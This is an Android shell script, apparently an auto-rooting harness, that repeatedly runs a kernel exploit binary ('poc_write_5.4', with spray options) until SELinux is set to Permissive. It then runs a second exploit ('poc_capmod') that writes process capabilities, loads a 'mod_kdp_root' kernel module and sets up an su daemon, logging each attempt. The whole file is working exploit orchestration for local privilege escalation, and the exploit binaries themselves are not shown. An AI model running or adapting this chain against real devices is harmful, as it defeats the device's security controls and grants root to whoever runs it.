#!/system/bin/sh
# SPDX-License-Identifier: GPL-2.0-only
exec > /sdcard/auto_root_log.txt 2>&1
echo "=== auto_root start $(date) ==="
cd /data/local/tmp || exit 1
rm -f /data/local/tmp/su.log /data/local/tmp/su_setup.log /data/local/tmp/su.sock /data/local/tmp/su_daemon.pid 2>/dev/null
i=0
while [ $i -lt 10 ]; do
  set -- $(cat /proc/loadavg 2>/dev/null)
  load=${1%%.*}
  case "$load" in ''|*[!0-9]*) break;; esac
  if [ "$load" -lt 15 ]; then break; fi
  sleep 2
  i=$((i+1))
done
echo "[*] waited $((i*2))s for load, loadavg=$(cat /proc/loadavg 2>/dev/null)"
ok=0
for try in 1 2 3 4 5; do
  echo "=== selinux write try $try ==="
  ./poc_write_5.4 --selinux-only --enforcing-global --spray 4096 --spread 300
  rc=$?
  enf=$(getenforce 2>/dev/null)
  echo "write_selinux_rc=$rc enforce=$enf"
  if [ "$enf" = "Permissive" ]; then ok=1; break; fi
  sleep 8
done
if [ "$ok" != "1" ]; then
  echo "SELINUX_WRITE_FAILED"
  echo "=== auto_root end $(date) ==="
  exit 1
fi
cm_ok=0
for try in 1 2 3; do
  echo "=== capmod try $try ==="
  ./poc_capmod --write-caps --load-kdp-root /data/local/tmp/mod_kdp_root.ko --su-daemon --shell-cmd '
  id
  getenforce
  sed -n "/^Uid:/p;/^Gid:/p;/^Cap/p" /proc/self/status
  /system/bin/sh /data/local/tmp/su_setup.sh
  echo "su_setup_rc=$?"
  if [ -x /system/bin/su ] && [ -S /data/local/tmp/su.sock ]; then echo "su_ready=1"; else echo "su_ready=0"; fi
  echo AUTO_ROOT_DONE
'
  rc=$?
  echo "capmod_rc=$rc"
  if grep -q '^mod_kdp_root ' /proc/modules 2>/dev/null; then cm_ok=1; break; fi
  sleep 6
done
echo "capmod_ok=$cm_ok"
echo "=== auto_root end $(date) ==="
